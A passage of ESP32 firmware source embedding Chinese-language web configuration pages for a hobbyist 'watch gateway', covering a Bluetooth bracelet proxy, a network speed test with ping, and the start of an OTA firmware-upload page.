  btPolling=true;
  pollBt();
}
async function pollBt(){
  if(!btPolling)return;
  let d=await api('/p4/bt/scan');
  if(!d.ok){btPolling=false;document.getElementById('btScanResult').innerHTML='<span style="color:#e74c3c">扫描失败</span>';document.getElementById('btnBtScan').disabled=false;return}
  if(d.scanning){setTimeout(pollBt,700);return}
  btPolling=false;
  document.getElementById('btnBtScan').disabled=false;
  let box=document.getElementById('btScanResult');
  if(!d.ready||!d.devices||d.devices.length===0){box.innerHTML='<span class=muted>未发现蓝牙设备</span>';return}
  let html='<div class=device-list>';
  for(let dev of d.devices){
    let n=esc(dev.name||'未命名设备').replace(/'/g,"\\'");
    let a=esc(dev.address);
    html+=`<div class=device-item onclick="chooseBt('${a}','${n}')"><div class=device-name>${esc(dev.name||'未命名设备')}</div><div class=device-meta>${a} · ${dev.rssi} dBm</div></div>`;
  }
  html+='</div>';
  box.innerHTML=html;
}
function chooseBt(addr,name){document.getElementById('btAddr').value=addr;document.getElementById('btName').value=name;document.getElementById('btScanResult').innerHTML='<span class=muted>已选择：'+esc(name)+'（'+esc(addr)+'）</span>'}

async function connectBt(){
  let addr=document.getElementById('btAddr').value.trim();
  let name=document.getElementById('btName').value.trim()||addr;
  let key=document.getElementById('btKey').value.trim();
  if(!addr){alert('请输入或选择手环蓝牙地址');return}
  document.getElementById('btStatus').textContent='正在连接 '+addr+' ...';
  document.getElementById('btnBtConnect').disabled=true;
  document.getElementById('btnBtTest').disabled=true;
  let d=await api('/p4/bt/connect?address='+encodeURIComponent(addr)+'&name='+encodeURIComponent(name)+'&key='+encodeURIComponent(key));
  document.getElementById('btnBtConnect').disabled=false;
  document.getElementById('btnBtTest').disabled=false;
  if(!d.ok){document.getElementById('btStatus').innerHTML='<span style="color:#e74c3c">连接失败：'+esc(d.error)+'</span>';return}
  let s='✅ 蓝牙已连接 (SPP通道:'+d.sppChannel+')<br>名称: '+esc(d.name)+'<br>地址: '+esc(d.address);
  if(d.keySet)s+='<br>密钥: 已设置';
  document.getElementById('btStatus').innerHTML=s;
  refreshStatus();
}

async function testBt(){
  let addr=document.getElementById('btAddr').value.trim();
  if(!addr){alert('请输入或选择手环蓝牙地址');return}
  document.getElementById('btStatus').textContent='正在测试连接 '+addr+' ...';
  document.getElementById('btnBtConnect').disabled=true;
  document.getElementById('btnBtTest').disabled=true;
  let d=await api('/p4/bt/connect?address='+encodeURIComponent(addr)+'&name=test&key=test');
  document.getElementById('btnBtConnect').disabled=false;
  document.getElementById('btnBtTest').disabled=false;
  if(!d.ok){
    document.getElementById('btStatus').innerHTML='<span style="color:#e74c3c">测试失败：'+esc(d.error)+'</span><br><span style="font-size:.85em;opacity:.7">请检查：1.MAC地址是否正确 2.设备是否在配对范围内 3.设备是否已开启</span>';
    return;
  }
  let s='✅ 测试连接成功 (SPP通道:'+d.sppChannel+')<br>设备: '+esc(d.name)+'<br>地址: '+esc(d.address);
  s+='<br><span style="font-size:.85em;opacity:.7">手环应已弹出配对请求，请确认配对</span>';
  document.getElementById('btStatus').innerHTML=s;
  refreshStatus();
}

async function confirmSave(){
  let ssid=document.getElementById('wifiSsid').value.trim();
  let pass=document.getElementById('wifiPass').value;
  let key=document.getElementById('btKey').value.trim();
  if(!ssid){alert('请先填写WiFi名称');return}
  document.getElementById('confirmStatus').textContent='正在保存...';
  let d=await api('/p4/wifi/confirm',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({ssid:ssid,password:pass,btKey:key})});
  if(!d.ok){document.getElementById('confirmStatus').innerHTML='<span style="color:#e74c3c">保存失败：'+esc(d.error)+'</span>';return}
  let s='✅ 配置已写入NVS（未重启）<br>';
  s+='WiFi: '+(d.wifiConnected?'<span class=badge-on>已连接 ✓</span>':'<span class=badge-off>未连接 ✗</span>');
  s+=' 蓝牙: '+(d.btConnected?'<span class=badge-on>已连接 ✓</span>':'<span class=badge-off>未连接 ✗</span>');
  s+=' 密钥: '+(d.keySaved?'<span class=badge-on>已保存 ✓</span>':'<span class=badge-off>未设置 ✗</span>');
  if(!d.wifiConnected)s+='<br><span style="color:#e67e22;font-size:.85em">⚠ WiFi未连接！配置已保存但上网不可用。请返回上方点"连接WiFi"。</span>';
  if(!d.btConnected)s+='<br><span style="color:#e67e22;font-size:.85em">⚠ 蓝牙未连接！请返回上方点"连接手环"。</span>';
  document.getElementById('confirmStatus').innerHTML=s;
}

async function startProxy(){
  let pkg=document.getElementById('packageName').value.trim();
  if(!pkg){alert('请输入快应用包名');return}
  document.getElementById('proxyStatus').textContent='正在启动...';
  document.getElementById('btnStart').disabled=true;
  let d=await api('/p4/proxy/start',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({package:pkg})});
  document.getElementById('btnStart').disabled=false;
  if(!d.ok){document.getElementById('proxyStatus').innerHTML='<span style="color:#e74c3c">启动失败：'+esc(d.error)+'</span>';return}
  document.getElementById('proxyStatus').innerHTML='▶ 代理已启动<br>包名: '+esc(d.package);
  refreshStatus();
}

async function stopProxy(){
  document.getElementById('proxyStatus').textContent='正在停止...';
  document.getElementById('btnStop').disabled=true;
  let d=await api('/p4/proxy/stop',{method:'POST'});
  document.getElementById('btnStop').disabled=false;
  if(!d.ok){document.getElementById('proxyStatus').innerHTML='<span style="color:#e74c3c">停止失败：'+esc(d.error)+'</span>';return}
  document.getElementById('proxyStatus').innerHTML='⏹ 代理已停止<br>请求数: '+(d.fetchCount||0)+' 错误: '+(d.fetchErrors||0);
  refreshStatus();
}

async function refreshStatus(){
  let d=await api('/p4/status');
  if(!d.ok)return;
  let wStat;
  if(d.wifiConnected){wStat='<span class=badge-on>已连接</span> '+esc(d.wifiSsid)+' IP:'+esc(d.wifiIp);}
  else if(d.wifiConnecting){wStat='<span class=badge-run>连接中</span> '+esc(d.wifiSsid);}
  else{wStat='<span class=badge-off>未连接</span>';if(d.wifiError)wStat+=' <span style="color:#e74c3c">'+esc(d.wifiError)+'</span>';}
  let s='WiFi: '+wStat;
  s+='<br>蓝牙: '+(d.btConnected?'<span class=badge-on>已连接</span> '+esc(d.btName):'<span class=badge-off>未连接</span>');
  if(d.btKeySet)s+=' <span class=badge-on>密钥已设</span>';
  if(d.btConnected){
    s+='<br>SPP通道: '+d.sppChannel;
    if(d.btAddr)s+='<br>地址: '+esc(d.btAddr);
  }
  s+='<br>代理: '+(d.proxyRunning?'<span class=badge-run>运行中</span>':'<span class=badge-off>已停止</span>');
  s+='<br>包名: '+esc(d.activePackage||'未设置');
  s+='<br>对端包名: '+esc(d.peerPackage||'未声明');
  s+='<br>握手: '+(d.hsDone?'<span class=badge-on>完成</span>':'<span class=badge-off>未完成</span>');
  s+='<br>请求数: '+d.fetchCount+' 错误: '+d.fetchErrors;
  if(d.lastFetchUrl)s+='<br>最近请求: '+esc(d.lastFetchUrl)+' ['+d.lastFetchStatus+']';
  document.getElementById('fullStatus').innerHTML=s;
  // 启用/禁用按钮
  document.getElementById('btnStart').disabled=d.proxyRunning||!d.btConnected;
  document.getElementById('btnStop').disabled=!d.proxyRunning;
  // 回填已保存的配置
  if(d.activePackage&&!document.getElementById('packageName').value)document.getElementById('packageName').value=d.activePackage;
  if(d.wifiSsid&&!document.getElementById('wifiSsid').value)document.getElementById('wifiSsid').value=d.wifiSsid;
  if(d.btAddr&&!document.getElementById('btAddr').value){document.getElementById('btAddr').value=d.btAddr;document.getElementById('btName').value=d.btName;}
  if(d.btKeySet&&!document.getElementById('btKey').value)document.getElementById('btKey').value='••••';
}

function switchProj(t){
  var names={1:'项目1（手表网关）',2:'项目2（BLE广播）',3:'项目3（WiFi抓包）',4:'项目4（手环上网·废弃）',5:'项目5（网络测速）',6:'空中升级'};
  if(!confirm('确定切换到'+names[t]+'吗？设备将重启。'))return;
  api('/setup/project/switch?target='+t,{method:'POST'}).then(d=>{if(d.ok)document.body.innerHTML='<div style="text-align:center;padding:40px"><h2>🔄 正在切换...</h2><p>设备重启中，请等待约15秒后重新连接WiFi热点</p></div>';else alert('切换失败:'+(d.error||''))});
}

// 定时刷新状态
statusTimer=setInterval(refreshStatus,3000);
refreshStatus();
</script>
</body></html>
)HTML4";
// ====== 项目5：网络测速 Web UI ======
const char kProject5WebUi[] PROGMEM = R"HTML5(
<!DOCTYPE html><html lang=zh-CN><head>
<meta charset=utf-8><meta name=viewport content="width=device-width,initial-scale=1">
<title>xiazixua ESP32 - 网络测速</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:system-ui,-apple-system,sans-serif;background:#0f1117;color:#e0e0e0;padding:12px;max-width:480px;margin:0 auto}
.card{background:#1a1d29;border-radius:12px;padding:16px;margin-bottom:12px;border:1px solid #2a2d3a}
h2{font-size:18px;color:#58a5ff;margin-bottom:12px}
h3{font-size:14px;color:#aaa;margin-bottom:8px}
.muted{color:#666;font-size:12px}
input,select,button{font-family:inherit;font-size:14px;border-radius:8px;border:1px solid #3a3d4a;background:#252836;color:#e0e0e0;padding:8px 12px;outline:none}
input[type=text],input[type=password],input[type=number],select{width:100%;margin-bottom:8px}
input:focus,select:focus{border-color:#58a5ff}
button{cursor:pointer;padding:8px 16px;margin-right:4px;margin-bottom:4px}
button:active{transform:scale(.97)}
.btn-blue{background:#2c6bed;color:#fff;border:none}
.btn-green{background:#27ae60;color:#fff;border:none}
.btn-orange{background:#e67e22;color:#fff;border:none}
.btn-red{background:#e74c3c;color:#fff;border:none}
.btn-purple{background:#6c5ce7;color:#fff;border:none}
.badge-on{background:#27ae60;color:#fff;padding:2px 8px;border-radius:4px;font-size:12px}
.badge-off{background:#e74c3c;color:#fff;padding:2px 8px;border-radius:4px;font-size:12px}
.status-box{background:#11131a;border-radius:8px;padding:12px;font-size:13px;min-height:40px;word-break:break-all}
.flex{display:flex;gap:8px;flex-wrap:wrap;align-items:center}
.switch-btn{display:block;width:100%;padding:10px;margin-top:8px;border-radius:8px;border:1px solid #3a3d4a;background:#252836;color:#e0e0e0;cursor:pointer;font-size:14px}
.switch-btn:active{transform:scale(.98)}
.log-box{background:#11131a;border-radius:8px;padding:8px;max-height:200px;overflow-y:auto;font-size:12px;font-family:monospace}
.log-box div{padding:2px 0;border-bottom:1px solid #1a1d29}
a{color:#58a5ff}
.gauge-wrap{display:flex;justify-content:center;padding:10px 0}
#waveCanvas{width:100%;height:80px;border-radius:8px;background:#11131a;margin-top:8px}
</style></head><body>

<h2>xiazixua ESP32 Watch Gateway</h2>

<div class=card>
<h3>WiFi 连接</h3>
<div id=wifiStatus class=status-box>加载中...</div>
<div class=flex style="margin-top:8px">
<button class=btn-blue onclick=scanWifi()>扫描WiFi</button>
</div>
<div id=wifiList style="margin-top:8px"></div>
<input type=text id=ssid placeholder="WiFi名称(SSID)">
<input type=password id=password placeholder="WiFi密码（无密码留空）">
<div class=flex>
<button class=btn-green onclick=connectWifi()>连接WiFi</button>
<button class=btn-orange onclick=saveWifi()>保存WiFi</button>
</div>
</div>

<div class=card>
<h3>网络测速</h3>
<div class=flex style="margin-bottom:8px">
<label style="font-size:13px">测速视图：</label>
<select id=viewMode onchange=updateView()>
<option value=gauge>指针表盘</option>
<option value=wave>波浪条纹</option>
<option value=both>同时显示</option>
</select>
</div>
<div class=flex style="margin-bottom:8px">
<label style="font-size:13px">单位：</label>
<select id=unit>
<option value=kb>KB/s</option>
<option value=mb>MB/s</option>
<option value=gb>GB/s</option>
</select>
</div>
<div class=flex style="margin-bottom:8px">
<label style="font-size:13px">下行时长：</label>
<select id=dlDuration>
<option value=10>10秒</option>
<option value=20 selected>20秒</option>
<option value=30>30秒</option>
<option value=50>50秒</option>
<option value=120>2分钟</option>
<option value=300>5分钟</option>
<option value=600>10分钟</option>
<option value=0>无限制</option>
</select>
</div>
<div class=flex style="margin-bottom:8px">
<label style="font-size:13px">上行时长：</label>
<select id=ulDuration>
<option value=10>10秒</option>
<option value=20 selected>20秒</option>
<option value=30>30秒</option>
<option value=50>50秒</option>
<option value=120>2分钟</option>
<option value=300>5分钟</option>
<option value=600>10分钟</option>
<option value=0>无限制</option>
</select>
</div>
<div class=flex style="margin-bottom:8px">
<label style="font-size:13px">测速地址：</label>
<select id=hostSel onchange=onHostChange()>
<option value=bing.com>bing.com</option>
<option value=baidu.com>baidu.com</option>
<option value=custom>自定义...</option>
</select>
</div>
<div id=customHostWrap style="display:none;margin-bottom:8px">
<input type=text id=customHost placeholder="网址或IP地址（如 192.168.1.1）">
</div>

<div id=gaugeView class=gauge-wrap>
<svg width=240 height=140 viewBox="0 0 240 140" xmlns="http://www.w3.org/2000/svg">
<path d="M 20 120 A 100 100 0 0 1 220 120" stroke="#2a2d3a" stroke-width=12 fill=none stroke-linecap=round/>
<path id=gaugeArc d="M 20 120 A 100 100 0 0 1 220 120" stroke="#27ae60" stroke-width=12 fill=none stroke-linecap=round stroke-dasharray=314 stroke-dashoffset=314 style="transition:stroke-dashoffset .3s ease,stroke .3s"/>
<line id=gaugeNeedle x1=120 y1=120 x2=120 y2=40 stroke=#e0e0e0 stroke-width=3 stroke-linecap=round transform="rotate(-90 120 120)"/>
<circle cx=120 cy=120 r=8 fill=#3a3d4a stroke=#e0e0e0 stroke-width=2/>
<text id=gaugeVal x=120 y=100 text-anchor=middle fill=#27ae60 font-size=24 font-weight=bold style="font-family:system-ui">0.00</text>
<text id=gaugeUnit x=120 y=118 text-anchor=middle fill=#888 font-size=12 style="font-family:system-ui">KB/s</text>
</svg>
</div>

<canvas id=waveCanvas width=440 height=80></canvas>

<div class=flex style="margin-top:8px">
<button id=btnDownload class=btn-green onclick=startDownload()>开始下行测速</button>
<button id=btnUpload class=btn-blue onclick=startUpload()>开始上行测速</button>
<button id=btnStop class=btn-red onclick=stopTest() disabled>停止</button>
</div>

<div id=testResult class=status-box style="margin-top:8px">点击按钮开始测速</div>
</div>

<div class=card>
<h3>网络连通性测试 (Ping)</h3>
<input type=text id=pingHost placeholder="网址或IP地址（默认 baidu.com）">
<div class=flex style="margin-bottom:8px">
<label style="font-size:13px">次数：</label>
<select id=pingCount>
<option value=5 selected>5次</option>
<option value=10>10次</option>
<option value=20>20次</option>
<option value=50>50次</option>
</select>
</div>
<button class=btn-purple onclick=startPing()>开始 Ping</button>
<div id=pingResult class=status-box style="margin-top:8px">填写网址或IP进行Ping测试</div>
</div>

<div class=card>
<h3 style="color:#e67e22">切换项目</h3>
<div class=flex>
<button class=btn-blue onclick=switchProj(1)>项目1</button>
<button class=btn-blue onclick=switchProj(2)>项目2</button>
<button class=btn-blue onclick=switchProj(3)>项目3</button>
<button class=btn-blue onclick=switchProj(4)>项目4</button>
<button class=btn-orange onclick=switchProj(6)>空中升级</button>
</div>
</div>

<script>
var testRunning=false,pollTimer=null,speedHistory=[],maxSpeedSeen=1;
function esc(s){return String(s||'').replace(/[&<>"]/g,c=>({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;'}[c]))}
async function api(u,o){o=o||{};o.headers=o.headers||{};try{let r=await fetch(u,o);let t=await r.text();try{return JSON.parse(t)}catch(e){return{ok:false,error:t}}}catch(e){return{ok:false,error:String(e)}}}
function getHost(){var s=document.getElementById('hostSel').value;if(s==='custom')return document.getElementById('customHost').value||'bing.com';return s}
function getUnit(){return document.getElementById('unit').value}
function getUnitLabel(){return{'kb':'KB/s','mb':'MB/s','gb':'GB/s'}[getUnit()]}
function formatSpeed(kbps){var u=getUnit();if(u==='mb')return(kbps/1024).toFixed(2);if(u==='gb')return(kbps/1048576).toFixed(3);return kbps.toFixed(1)}
function onHostChange(){var s=document.getElementById('hostSel').value;document.getElementById('customHostWrap').style.display=(s==='custom')?'block':'none'}

function updateGauge(kbps){
var val=parseFloat(formatSpeed(kbps));
var unit=getUnitLabel();
var maxVal=parseFloat(formatSpeed(maxSpeedSeen*1.2+1));
var pct=Math.min(val/Math.max(maxVal,0.1),1);
var arc=document.getElementById('gaugeArc');
arc.setAttribute('stroke-dashoffset',Math.round(314*(1-pct)));
var color=pct<0.3?'#e74c3c':pct<0.6?'#f39c12':'#27ae60';
arc.setAttribute('stroke',color);
var needle=document.getElementById('gaugeNeedle');
var angle=-90+pct*180;
needle.setAttribute('transform','rotate('+angle.toFixed(1)+' 120 120)');
document.getElementById('gaugeVal').textContent=val.toFixed(2);
document.getElementById('gaugeVal').setAttribute('fill',color);
document.getElementById('gaugeUnit').textContent=unit;
}

function drawWave(kbps){
speedHistory.push(kbps);
if(speedHistory.length>100)speedHistory.shift();
var c=document.getElementById('waveCanvas');
var ctx=c.getContext('2d');
var w=c.width,h=c.height;
ctx.clearRect(0,0,w,h);
var maxVal=maxSpeedSeen*1.2+1;
var n=speedHistory.length;
if(n<2){ctx.fillStyle='#666';ctx.font='12px system-ui';ctx.fillText('等待数据...',w/2-30,h/2);return}
ctx.beginPath();
ctx.moveTo(0,h);
for(var i=0;i<n;i++){
var x=(i/(n-1))*w;
var y=h-(speedHistory[i]/maxVal)*h*0.9;
if(i===0)ctx.lineTo(x,y);else ctx.lineTo(x,y);
}
ctx.lineTo(w,h);
ctx.closePath();
var grad=ctx.createLinearGradient(0,0,0,h);
grad.addColorStop(0,'#e74c3c');
grad.addColorStop(0.3,'#f39c12');
grad.addColorStop(0.6,'#27ae60');
grad.addColorStop(1,'rgba(39,174,96,0.1)');
ctx.fillStyle=grad;
ctx.fill();
ctx.beginPath();
for(var i=0;i<n;i++){
var x=(i/(n-1))*w;
var y=h-(speedHistory[i]/maxVal)*h*0.9;
if(i===0)ctx.moveTo(x,y);else ctx.lineTo(x,y);
}
ctx.strokeStyle='#58a5ff';
ctx.lineWidth=2;
ctx.stroke();
var curVal=parseFloat(formatSpeed(speedHistory[n-1]));
ctx.fillStyle='#e0e0e0';
ctx.font='bold 14px system-ui';
ctx.fillText(curVal.toFixed(2)+' '+getUnitLabel(),10,18);
}

function updateView(){
var v=document.getElementById('viewMode').value;
document.getElementById('gaugeView').style.display=(v==='wave')?'none':'flex';
document.getElementById('waveCanvas').style.display=(v==='gauge')?'none':'block';
}

async function startDownload(){
if(testRunning)return;
testRunning=true;speedHistory=[];maxSpeedSeen=1;
document.getElementById('btnDownload').disabled=true;
document.getElementById('btnUpload').disabled=true;
document.getElementById('btnStop').disabled=false;
document.getElementById('testResult').textContent='开始下行测速...';
var host=getHost();var dur=parseInt(document.getElementById('dlDuration').value);
var d=await api('/p5/speedtest/download?host='+encodeURIComponent(host)+'&duration='+dur);
if(!d.ok){document.getElementById('testResult').textContent='启动失败: '+(d.error||'');testRunning=false;document.getElementById('btnDownload').disabled=false;document.getElementById('btnUpload').disabled=false;document.getElementById('btnStop').disabled=true;return}
pollStatus();
}

async function startUpload(){
if(testRunning)return;
testRunning=true;speedHistory=[];maxSpeedSeen=1;
document.getElementById('btnDownload').disabled=true;
document.getElementById('btnUpload').disabled=true;
document.getElementById('btnStop').disabled=false;
document.getElementById('testResult').textContent='开始上行测速...';
var host=getHost();var dur=parseInt(document.getElementById('ulDuration').value);
var d=await api('/p5/speedtest/upload?host='+encodeURIComponent(host)+'&duration='+dur);
if(!d.ok){document.getElementById('testResult').textContent='启动失败: '+(d.error||'');testRunning=false;document.getElementById('btnDownload').disabled=false;document.getElementById('btnUpload').disabled=false;document.getElementById('btnStop').disabled=true;return}
pollStatus();
}

function pollStatus(){
pollTimer=setInterval(async()=>{
var d=await api('/p5/speedtest/status');
if(!d.ok)return;
var kbps=d.kbps||0;
if(kbps>maxSpeedSeen)maxSpeedSeen=kbps;
updateGauge(kbps);
drawWave(kbps);
var val=parseFloat(formatSpeed(kbps));
var unit=getUnitLabel();
var totalKB=(d.totalBytes/1024).toFixed(1);
var elapsedS=(d.elapsedMs/1000).toFixed(1);
var modeLabel=d.mode==='download'?'下行':'上行';
if(d.running){
document.getElementById('testResult').innerHTML=modeLabel+'测速中... '+val.toFixed(2)+' '+unit+'<br>已传输: '+totalKB+' KB, 耗时: '+elapsedS+'s';
}else if(d.completed||d.stopped){
clearInterval(pollTimer);pollTimer=null;testRunning=false;
document.getElementById('btnDownload').disabled=false;
document.getElementById('btnUpload').disabled=false;
document.getElementById('btnStop').disabled=true;
var maxVal=parseFloat(formatSpeed(d.maxKbps));
var stopMsg=d.stopped?' (已停止)':'';
document.getElementById('testResult').innerHTML='<b>'+modeLabel+'测速完成'+stopMsg+'</b><br>平均速度: '+val.toFixed(2)+' '+unit+'<br>峰值速度: '+maxVal.toFixed(2)+' '+unit+'<br>总传输: '+totalKB+' KB<br>耗时: '+elapsedS+'s<br>主机: '+esc(d.host);
}
},300);
}

async function stopTest(){
if(pollTimer){clearInterval(pollTimer);pollTimer=null}
testRunning=false;
document.getElementById('btnDownload').disabled=false;
document.getElementById('btnUpload').disabled=false;
document.getElementById('btnStop').disabled=true;
document.getElementById('testResult').textContent='正在停止...';
await api('/p5/speedtest/stop',{method:'POST'});
document.getElementById('testResult').textContent='已停止';
}

async function startPing(){
var host=document.getElementById('pingHost').value||'baidu.com';
var count=parseInt(document.getElementById('pingCount').value);
document.getElementById('pingResult').textContent='Ping中...';
var d=await api('/p5/ping?host='+encodeURIComponent(host)+'&count='+count);
if(!d.ok){document.getElementById('pingResult').textContent='Ping失败: '+(d.error||'');return}
if(!d.resolved){document.getElementById('pingResult').innerHTML='DNS解析失败，无法解析 '+esc(host);return}
var html='IP地址: '+esc(d.ip)+'<br>发送: '+d.sent+' 接收: '+d.received+' 丢失: '+d.loss+'%';
if(d.received>0){
html+='<br>最小RTT: '+d.minRtt+'ms 最大: '+d.maxRtt+'ms 平均: '+d.avgRtt+'ms';
}
html+='<br><br>';
if(d.pings){
d.pings.forEach(function(p){
if(p.ok)html+='seq '+p.seq+': '+p.rtt+'ms ✓<br>';
else html+='seq '+p.seq+': 超时 ✗<br>';
});
}
document.getElementById('pingResult').innerHTML=html;
}

async function scanWifi(){
document.getElementById('wifiList').innerHTML='扫描中...';
var d=await api('/p5/wifi/scan?start=1');
if(!d.ok){document.getElementById('wifiList').innerHTML='扫描启动失败: '+(d.error||'');return}
var tries=0;
var pollScan=function(){
tries++;
if(tries>20){document.getElementById('wifiList').innerHTML='扫描超时';return}
api('/p5/wifi/scan').then(function(d){
if(!d.ok){document.getElementById('wifiList').innerHTML='扫描失败';return}
if(d.scanning){document.getElementById('wifiList').innerHTML='扫描中... ('+tries*0.5+'s)';setTimeout(pollScan,500);return}
if(!d.ready||!d.networks){setTimeout(pollScan,500);return}
if(d.networks.length===0){document.getElementById('wifiList').innerHTML='未找到WiFi';return}
var h='找到 '+d.networks.length+' 个WiFi：<br>';
d.networks.forEach(function(n){
h+='<div style="padding:6px;border-bottom:1px solid #2a2d3a;cursor:pointer" onclick="document.getElementById(\'ssid\').value=\''+esc(n.ssid).replace(/'/g,"\\'")+'\'">';
h+=esc(n.ssid)+' ('+n.rssi+'dBm)';
if(n.secured)h+=' 🔒';
h+='</div>';
});
document.getElementById('wifiList').innerHTML=h;
});
};
setTimeout(pollScan,500);
}

async function connectWifi(){
var ssid=document.getElementById('ssid').value;
var pass=document.getElementById('password').value;
if(!ssid){document.getElementById('wifiStatus').textContent='请输入WiFi名称';return}
document.getElementById('wifiStatus').textContent='连接中: '+ssid+'...';
var d=await api('/p5/wifi/connect',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'ssid='+encodeURIComponent(ssid)+'&password='+encodeURIComponent(pass)});
if(d.ok){if(d.connecting){document.getElementById('wifiStatus').textContent='连接中: '+ssid+'...请等待';setTimeout(loadWifiStatus,3000);setTimeout(loadWifiStatus,6000);setTimeout(loadWifiStatus,10000)}else{document.getElementById('wifiStatus').innerHTML='✅ 已连接 '+esc(ssid)+'<br>IP: '+esc(d.staIp||d.ip);loadWifiStatus()}}
else{document.getElementById('wifiStatus').textContent='连接失败: '+(d.error||'')}
}

async function saveWifi(){
var ssid=document.getElementById('ssid').value;
var pass=document.getElementById('password').value;
var d=await api('/p5/wifi/save',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'ssid='+encodeURIComponent(ssid)+'&password='+encodeURIComponent(pass)});
document.getElementById('wifiStatus').textContent=d.ok?('已保存 '+ssid):('保存失败: '+(d.error||''));
}

async function loadWifiStatus(){
var d=await api('/p5/wifi/status');
if(d.ok){
var s='WiFi: '+(d.connected?('✅ 已连接 '+esc(d.ssid)+'<br>IP: '+esc(d.ip)):('❌ 未连接'));
document.getElementById('wifiStatus').innerHTML=s;
}
}

async function switchProj(n){
var names={1:'项目1(手表网关)',2:'项目2(BLE广播)',3:'项目3(WiFi抓包)',4:'项目4(手环上网·废弃)',5:'项目5(网络测速)',6:'空中升级'};
if(!confirm('确认切换到'+names[n]+'？设备将重启'))return;
var d=await api('/system/switch-project?id='+n,{method:'POST'});
if(d.ok)document.getElementById('wifiStatus').textContent='切换中...设备将重启';
}

loadWifiStatus();
updateView();
</script>
</body></html>
)HTML5";


// ====== OTA 空中升级 Web UI ======
const char kOtaWebUi[] PROGMEM = R"HTMLOTA(
<!DOCTYPE html><html lang=zh-CN><head>
<meta charset=utf-8><meta name=viewport content="width=device-width,initial-scale=1">
<title>xiazixua ESP32 - 空中升级</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:system-ui,-apple-system,sans-serif;background:#0f1117;color:#e0e0e0;padding:12px;max-width:480px;margin:0 auto}
.card{background:#1a1d29;border-radius:12px;padding:16px;margin-bottom:12px;border:1px solid #2a2d3a}
h2{font-size:18px;color:#58a5ff;margin-bottom:12px}
h3{font-size:14px;color:#aaa;margin-bottom:8px}
.muted{color:#666;font-size:12px}
input,select,button{font-family:inherit;font-size:14px;border-radius:8px;border:1px solid #3a3d4a;background:#252836;color:#e0e0e0;padding:8px 12px;outline:none}
input[type=text]{width:100%;margin-bottom:8px}
input:focus{border-color:#58a5ff}
button{cursor:pointer;padding:8px 16px;margin-right:4px;margin-bottom:4px}
button:active{transform:scale(.97)}
.btn-blue{background:#2c6bed;color:#fff;border:none}
.btn-green{background:#27ae60;color:#fff;border:none}
.btn-orange{background:#e67e22;color:#fff;border:none}
.btn-red{background:#e74c3c;color:#fff;border:none}
.status-box{background:#11131a;border-radius:8px;padding:12px;font-size:13px;min-height:40px;word-break:break-all}
.flex{display:flex;gap:8px;flex-wrap:wrap}
.switch-btn{display:block;width:100%;padding:10px;margin-top:8px;border-radius:8px;border:1px solid #3a3d4a;background:#252836;color:#e0e0e0;cursor:pointer;font-size:14px}
.led-indicator{display:inline-block;width:12px;height:12px;border-radius:50%;background:#333;margin-right:6px;vertical-align:middle}
.led-on{background:#27ae60;box-shadow:0 0 6px #27ae60}
.led-blink{background:#f39c12;animation:blink .5s infinite}
@keyframes blink{0%,50%{opacity:1}51%,100%{opacity:.3}}
a{color:#58a5ff}
.upload-item{border:1px solid #3a3d4a;border-radius:8px;padding:12px;margin-bottom:12px;background:#252836}
</style></head><body>

<h2>xiazixua ESP32 Watch Gateway - 空中升级</h2>

<div class=card>
<h3>设备信息</h3>
<div id=deviceInfo class=status-box>加载中...</div>
</div>

<div class=card>
<h3>新建更新包</h3>
<p class=muted style="margin-bottom:8px">上传固件文件，设置刷写地址后点击升级。ESP32将闪烁LED指示进度，完成后常亮2秒再重启。</p>
<p class=muted style="color:#27ae60;margin-bottom:8px">✅ 固件升级支持自动回滚保护：如果新固件启动失败，设备将自动恢复到上一个正常固件。</p>

<div class=upload-item>
<h3>固件 (firmware.bin) - 支持回滚保护</h3>
<input type=text id=addr1 value=0x10000 placeholder="刷写地址（默认0x10000）">
<input type=file id=file1 accept=".bin" style="margin-bottom:8px">
<button class=btn-green onclick=uploadFile(1)>上传固件</button>
</div>

<div class=upload-item>
<h3>Bootloader (bootloader.bin)</h3>
<input type=text id=addr2 value=0x1000 placeholder="刷写地址（默认0x1000）">
<input type=file id=file2 accept=".bin" style="margin-bottom:8px">
<button class=btn-green onclick=uploadFile(2)>上传Bootloader</button>
</div>

<div class=upload-item>
<h3>分区表 (partitions.bin)</h3>
<input type=text id=addr3 value=0x8000 placeholder="刷写地址（默认0x8000）">
<input type=file id=file3 accept=".bin" style="margin-bottom:8px">
<button class=btn-green onclick=uploadFile(3)>上传分区表</button>
</div>

<div class=upload-item>
<h3>自定义文件</h3>
<input type=text id=addr4 placeholder="刷写地址（如0x100000）">
<input type=file id=file4 accept=".bin" style="margin-bottom:8px">
<button class=btn-green onclick=uploadFile(4)>上传自定义</button>
</div>

<div id=uploadResult class=status-box style="margin-top:8px"></div>
</div>

<div class=card>
<h3>升级状态</h3>
<div class=flex style="margin-bottom:8px">
<span class=led-indicator id=ledIndicator></span>
<span id=ledText>空闲</span>
</div>
<div id=otaStatus class=status-box>就绪</div>
</div>

<div class=card style="border:1px solid #e67e22">
<h3 style="color:#e67e22">切换项目</h3>
<div class=flex>
<button class=btn-blue onclick=switchProj(1)>项目1</button>
<button class=btn-blue onclick=switchProj(2)>项目2</button>
<button class=btn-blue onclick=switchProj(3)>项目3</button>
<button class=btn-blue onclick=switchProj(5)>项目5</button>
<button class=btn-blue onclick=switchProj(4)>项目4(废弃)</button>
</div>
</div>

<div class=card style="text-align:center;padding:16px">
<h3>关于作者</h3>
<p style="margin:4px 0">作者：xiazixua</p>
<p style="margin:4px 0"><a href="https://m.bilibili.com/space/2132666053" target="_blank" style="color:#58a5ff;text-decoration:underline">B站主页</a> | <a href="https://www.coolapk.com/u/21850863?from=qr" target="_blank" style="color:#58a5ff;text-decoration:underline">酷安主页</a></p>
</div>

<script>
async function api(path,opt={}){try{let r=await fetch(path,opt);let t=await r.text();try{return JSON.parse(t)}catch(e){return{ok:false,error:t}}}catch(e){return{ok:false,error:String(e)}}}
function esc(s){return String(s||'').replace(/&/g,'&amp;').replace(/</g,'&lt;')}

async function loadDeviceInfo(){
  let d=await api('/ota/status');
  if(d.ok){
